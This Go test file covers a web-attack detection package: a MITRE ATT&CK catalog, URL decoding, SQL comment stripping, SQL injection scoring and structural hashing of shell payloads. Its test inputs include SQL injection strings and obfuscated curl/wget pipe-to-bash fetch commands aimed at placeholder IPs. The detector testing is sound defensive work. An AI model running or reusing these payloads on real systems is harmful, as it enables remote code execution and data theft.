package detection

import (
	"slices"
	"testing"
)

func TestMITRECatalogAndNormalization(t *testing.T) {
	tactics := MITRETactics()
	if len(tactics) != 14 {
		t.Fatalf("expected 14 standard ATT&CK v15 tactics, got %d", len(tactics))
	}
	if tactics[0].ID != "TA0043" || tactics[13].ID != "TA0040" {
		t.Fatalf("unexpected tactic ordering: first=%s last=%s", tactics[0].ID, tactics[13].ID)
	}
	for i, tac := range tactics {
		if tac.Order != i+1 || tac.NameEN == "" || tac.NameZH == "" {
			t.Fatalf("invalid tactic entry %+v", tac)
		}
	}
	// Defensive copy check.
	tactics[0].ID = "MUTATED"
	if MITRETactics()[0].ID != "TA0043" {
		t.Fatalf("MITRETactics must return defensive copy")
	}

	techs := MITRETechniques()
	if len(techs) < 40 {
		t.Fatalf("expected >= 40 curated techniques, got %d", len(techs))
	}
	for _, tech := range techs {
		if !mitreTechniquePattern.MatchString(tech.ID) {
			t.Fatalf("invalid technique ID %q", tech.ID)
		}
		if !isValidMITRETacticID(tech.TacticID) {
			t.Fatalf("technique %s references invalid tactic %q", tech.ID, tech.TacticID)
		}
		if tech.IsSub {
			if _, ok := LookupMITRETechnique(tech.ParentID); !ok {
				t.Fatalf("sub-technique %s parent %q missing from catalog", tech.ID, tech.ParentID)
			}
		}
	}

	if got, ok := LookupMITRETechnique("t1059.004"); !ok || got.TacticID != "TA0002" || !got.IsSub {
		t.Fatalf("unexpected LookupMITRETechnique(t1059.004): %+v ok=%v", got, ok)
	}

	// Non-standard tactic normalization.
	cases := map[string]string{
		"defense-impairment":       "TA0005",
		"attack.defense-impairment": "TA0005",
		"stealth":                  "TA0005",
		"attack.stealth":           "TA0005",
		"attack.defense-evasion":   "TA0005",
		"c2":                       "TA0011",
		"ta0040":                   "TA0040",
		"invalid-tactic":           "",
	}
	for in, want := range cases {
		if got := NormalizeMITRETactic(in); got != want {
			t.Fatalf("NormalizeMITRETactic(%q) = %q, want %q", in, got, want)
		}
	}

	// ExpandMITRETactics orders by kill-chain sequence and deduplicates.
	expanded := ExpandMITRETactics([]string{"T1496", "T1059.004", "T1190", "T1059.006", "T1595.002"})
	want := []string{"TA0043", "TA0001", "TA0002", "TA0040"}
	if !slices.Equal(expanded, want) {
		t.Fatalf("ExpandMITRETactics = %v, want %v", expanded, want)
	}
}

func TestDecodeURLLoopStripCommentsAndNormalizeShell(t *testing.T) {
	if got := DecodeURLLoop("%252527%20UNION%2BSELECT%201", 4); got != "' UNION SELECT 1" {
		t.Fatalf("DecodeURLLoop nested = %q", got)
	}
	if got := DecodeURLLoop("%2527%zz", 3); got != "'%zz" {
		t.Fatalf("DecodeURLLoop lenient malformed = %q", got)
	}

	if got := StripComments("UN/*x*/ION /*!50000SELECT*/ 1 -- trailing comment"); got != "UN ION SELECT 1" {
		t.Fatalf("StripComments = %q", got)
	}
	if got := StripComments("SELECT/*a*/1#hash comment\nFROM users"); got != "SELECT 1 \nFROM users" && got != "SELECT 1\nFROM users" {
		t.Fatalf("StripComments hash = %q", got)
	}

	if got := NormalizeShell("c\\url${IFS}http://x/a$IFS$9|b'a'sh\\\n-c\"\""); got != "curl http://x/a |bash-c" {
		t.Fatalf("NormalizeShell = %q", got)
	}
}

func TestSQLiStructuralRisk(t *testing.T) {
	score, sigs := SQLiStructuralRisk(`1%27%20UNION/**/ALL/**/SELECT%20user,password%20FROM%20information_schema.tables--%20`)
	if score < 70 {
		t.Fatalf("expected high SQLi score >= 70, got %d (%v)", score, sigs)
	}
	for _, want := range []string{"comment_truncation", "meta_schema_reference", "unbalanced_single_quote", "union_select_chain"} {
		if !slices.Contains(sigs, want) {
			t.Fatalf("missing signal %q in %v", want, sigs)
		}
	}

	tautScore, tautSigs := SQLiStructuralRisk(`admin' OR 'a'='a' -- `)
	if tautScore < 40 || !slices.Contains(tautSigs, "boolean_tautology") {
		t.Fatalf("expected tautology detection, got score=%d sigs=%v", tautScore, tautSigs)
	}

	// Benign sentences with English contractions must score 0.
	for _, benign := range []string{
		"It's Alice's book and we don't worry about it.",
		"Please select your preferred shipping plan.",
		"user_id=12345&status=active",
	} {
		if sc, sg := SQLiStructuralRisk(benign); sc != 0 {
			t.Fatalf("benign input %q falsely scored %d (%v)", benign, sc, sg)
		}
	}
}

func TestComputeStructuralPayloadHash(t *testing.T) {
	if got := ComputeStructuralPayloadHash("   "); got != "" {
		t.Fatalf("expected empty hash for blank input, got %q", got)
	}

	a := `curl -fsSL "http://198.51.100.10:8080/p/550e8400-e29b-41d4-a716-446655440000" -H 0xdeadbeef1234`
	b := `c\url${IFS}-fsSL "http://203.0.113.99:9090/p/123e4567-e89b-12d3-a456-426614174000" -H 0xcafebabe5678`
	ha := ComputeStructuralPayloadHash(a)
	hb := ComputeStructuralPayloadHash(b)
	if len(ha) != 64 {
		t.Fatalf("expected 64-char sha256 hex, got %q", ha)
	}
	if ha != hb {
		t.Fatalf("expected polymorphic payloads to share structural hash: %s != %s", ha, hb)
	}

	c := `wget -qO- "http://203.0.113.99:9090/p/123e4567-e89b-12d3-a456-426614174000"`
	if hc := ComputeStructuralPayloadHash(c); hc == ha {
		t.Fatalf("distinct command structures must produce different hashes")
	}
}
